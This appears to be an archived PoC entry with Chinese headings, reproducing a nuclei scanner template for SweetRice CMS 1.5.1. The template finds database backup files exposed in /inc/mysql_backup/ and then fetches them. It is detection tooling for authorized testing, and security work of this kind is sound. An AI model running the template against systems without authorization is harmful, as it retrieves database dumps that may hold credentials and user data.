---
title: 'sweetrice-backup-disclosure: SweetRice CMS 1.5.1 - Backup Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: SweetRice CMS
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/sweetrice-backup-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/JyU0dkcD-Z2NJFWXDIC21E2VDW4ikeOP0APLcbE4YDTqwuhnAWRuS1QD3IJEPZVIfFghhyZDfbd9CoRka-tiwpEP8nhXcFsBqzbLwMOi
references:
- https://www.exploit-db.com/exploits/40718
- https://pentest-tools.com/vulnerabilities-exploits/sweetrice-cms-151-backup-disclosure_28852
- https://www.nmmapper.com/st/exploitdetails/40718/34380/sweetrice-151-backup-disclosure/
- https://vulners.com/exploitpack/EXPLOITPACK:C15E9B96903F8D0DAD8A99434EF55BCD
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sweetrice-backup-disclosure.yaml
- https://muirlandoracle.co.uk/2020/01/11/lazyadmin-write-up/
- https://notesbynisha.com/blog/lazyadmin-tryhackme-walkthrough/
- https://medium.com/@errorcode14/lazyadmin-d7408a569208
- https://dvanmosselbeen.github.io/TryHackMe_writeups/laszy-admin/
- https://www.exploit-db.com/exploits/40716
---

# sweetrice-backup-disclosure: SweetRice CMS 1.5.1 - Backup Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JyU0dkcD-Z2NJFWXDIC21E2VDW4ikeOP0APLcbE4YDTqwuhnAWRuS1QD3IJEPZVIfFghhyZDfbd9CoRka-tiwpEP8nhXcFsBqzbLwMOi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SweetRice CMS
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

Detected SweetRice-specific backups and generic .sql files exposed via directory listing in the SweetRice mysql_backup directory.

## PoC

```yaml
id: sweetrice-backup-disclosure

info:
  name: SweetRice CMS 1.5.1 - Backup Disclosure
  author: mananispiwpiw
  severity: medium
  description: |
    Detected SweetRice-specific backups and generic .sql files exposed via directory listing in the SweetRice mysql_backup directory.
  reference:
    - https://www.exploit-db.com/exploits/40718
  tags: sweetrice,cms,exposure,backup,misconfig

http:
  - raw:
      - |
        GET /inc/mysql_backup/ HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /inc/mysql_backup/{{backup_file}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - contains(body_1, 'Index of /inc/mysql_backup')
          - contains_any(body_2, 'INSERT INTO', 'CREATE TABLE', 'Table structure for')
          - status_code_1 == 200 && status_code_2 == 200
        condition: and

    extractors:
      - type: regex
        part: body_1
        name: backup_file
        internal: true
        group: 1
        regex:
          - "(mysql_bakup_[0-9]{14}-[0-9.]+\\.sql)"
          - "href=\"([a-zA-Z0-9._-]+\\.sql)\""
# digest: 490a0046304402203c4872702a9f0de670ee90640784c418a1234c35da68f239df47c8b0cbf7af76022033be91861af5aad60968494183d8c13eabbf80bf4b38fea79cb3ca6fa5b489e8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sweetrice-backup-disclosure-sweetrice-cms-1-5-1-backup-disclosure.yaml`](../../pocs/2026/2026_sweetrice-backup-disclosure-sweetrice-cms-1-5-1-backup-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/sweetrice-backup-disclosure.yaml
- https://www.exploit-db.com/exploits/40718
- https://pentest-tools.com/vulnerabilities-exploits/sweetrice-cms-151-backup-disclosure_28852
- https://www.nmmapper.com/st/exploitdetails/40718/34380/sweetrice-151-backup-disclosure/
- https://vulners.com/exploitpack/EXPLOITPACK:C15E9B96903F8D0DAD8A99434EF55BCD
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sweetrice-backup-disclosure.yaml
- https://muirlandoracle.co.uk/2020/01/11/lazyadmin-write-up/
- https://notesbynisha.com/blog/lazyadmin-tryhackme-walkthrough/
- https://medium.com/@errorcode14/lazyadmin-d7408a569208
- https://dvanmosselbeen.github.io/TryHackMe_writeups/laszy-admin/
- https://www.exploit-db.com/exploits/40716
